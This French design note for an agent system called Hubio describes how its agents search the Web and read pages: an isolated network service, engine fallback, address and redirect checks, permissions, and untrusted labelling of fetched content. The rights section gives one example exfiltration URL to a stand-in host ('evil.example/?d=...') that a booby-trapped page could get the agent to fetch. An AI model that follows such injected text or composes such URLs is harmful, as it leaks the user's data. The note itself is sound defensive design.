# Recherche et lecture du Web par les agents (décision 48)

Hubio et ses threads cherchent sur le Web et lisent des pages, **sans compte
ni clé d'API**. Demande de Maxence, 14 décembre 2026 : la plupart des moteurs
directement, un par défaut, une liste à choisir dans les réglages.

## Comment

- **`hubio-webd`** (crate `hubio-web`) : un petit service, le seul qui a le
  réseau pour les agents. Le cœur n'en a pas (`PrivateNetwork=yes`) : il
  vérifie les droits, étiquette et journalise, puis relaie par une socket
  Unix (`hubiod --webd`). `hubio-webd` ne voit ni les fichiers de
  l'utilisateur ni ses clés.
- **Chercher** : il lit la page de résultats du moteur, comme un navigateur
  (à la manière de SearXNG), d'abord par les blocs connus de chaque moteur,
  sinon par une lecture générique de tous les liens qui sortent du moteur
  (une page qui change ne casse pas tout). Les redirections des moteurs
  (`duckduckgo.com/l/?uddg=`, `bing.com/ck/a?u=a1…`, `google.com/url?q=`)
  sont défaites, les publicités écartées. Brave met ses résultats dans les
  données de la page : lus de là (ses liens passent par `/go/v1/…`).
- **Repli** : un moteur qui échoue (captcha, HTTP 429, page sans résultat
  lisible, réseau) cède la place au suivant, dans l'ordre de la liste ;
  40 s au plus en tout. L'outil rend les moteurs qui ont échoué et
  pourquoi (`failed_engines`) ; si aucun ne répond, l'agent le dit et donne
  un lien de recherche à cliquer, sans inventer.
- **Lire une page** (`web_read`) : GET, redirections suivies une à une
  (5 au plus, chaque hôte revérifié), 3 Mo et 15 s au plus, texte principal
  (`<article>`, `<main>`, sinon `<body>`, sans scripts, menus ni pieds de
  page), 12 000 caractères au plus. **Jamais** une adresse de la machine ou
  du réseau local (résolue, puis vérifiée avant la connexion), ni autre
  chose que http(s), ni une adresse avec identifiants.

- **Prendre une image** (`app_image_add`, pour une app générée) : https
  seulement, 8 Mo au plus, mêmes règles d'adresse et de redirection. Voir
  [apps-generees.md](apps-generees.md#images).

## Moteurs (Settings › Web search)

Dans l'ordre de repli : DuckDuckGo (défaut : sa page HTML est simple et
rarement bloquée), Bing, Brave Search, Mojeek, Startpage, Qwant, Ecosia,
Google (demande presque toujours JavaScript ou un captcha : dernier
recours), SearXNG (une instance choisie, la sienne ou une publique qui
permet le format JSON ; elle peut être sur la machine ou le réseau local).
La case « Try the other engines » coupe le repli.

Vu le 14 décembre 2026 sur les vraies pages (navigateur de l'app Claude,
connexion de Maxence) : DuckDuckGo, Bing, Brave et Ecosia lisibles ; Mojeek
a posé un captcha ; Qwant (lite redirige vers l'app JavaScript, 403) et
Startpage (résultats chargés après coup) ne donnent rien à un client sans
JavaScript ; Google demande JavaScript. Ils restent dans la liste, en repli.

## Droits et étiquettes

- `web_search` exige `net:search:read`, `web_read` `net:<hôte>:read`.
  Hubio et l'agent généraliste déclarent `net:*:read`.
- Une lecture : permise par défaut. Mais elle sort de la machine, donc une
  tâche **privée** demande (case `private.network`, Balanced : demander),
  et privée + non fiable est refusée (`both.network`, Balanced).
- Une tâche non fiable (elle a lu le Web ou un autre contenu qu'on n'a
  pas écrit) lit sans demander les adresses que `web_search` et `web_read`
  lui ont rendues (`Task::web_links`, en mémoire). Une adresse que l'agent
  compose lui-même passe par la case `untrusted.network` (Balanced :
  demander) : une page piégée pourrait lui faire écrire
  `https://evil.example/?d=<ce qu'il sait>`, et un GET est une sortie.
- L'hôte du droit est celui que `hubio-webd` lit : une seule analyse de
  l'adresse (WHATWG, `web_address`), adresse normalisée envoyée telle
  quelle. `hubio-webd` ne suit une redirection que sur le même site (au
  `www.` près) ; sinon il rend `moved_to`, et l'agent rappelle `web_read`
  (vérifié à son tour). Jamais de https vers http.
- Une instance SearXNG locale est permise, mais pas là où elle redirige.
- Une page trop imbriquée (plus de 4 000 niveaux estimés) n'est pas
  analysée : le parseur HTML est quadratique en profondeur.
- Tout ce qui revient est **non fiable** : le cœur étiquette la tâche
  (source « a Web search » ou « the Web (hôte) »), en plus de l'étiquette
  que rend l'outil. Les règles des tâches non fiables s'appliquent ensuite
  (Hubio ne délègue plus dans ce tour : un travail sur le Web part dans un
  thread de l'agent généraliste).

## Limites connues

- Lire des pages de moteurs est fragile : une page qui change, un captcha.
  Le repli et la lecture générique l'amortissent ; les blocs connus sont à
  revoir de temps en temps (`crates/hubio-web/src/engines.rs`).
- Pas de JavaScript : une page qui n'affiche rien sans lui ne se lit pas.
- Le texte est décodé en UTF-8 (une page dans un autre encodage peut avoir
  des caractères abîmés).
- La recherche n'a pas été essayée de bout en bout depuis le conteneur de
  Claude (les moteurs y sont bloqués) : seulement les pages réelles par le
  navigateur de Maxence, et la lecture d'une page (github.com) de bout en
  bout avec Gemini.
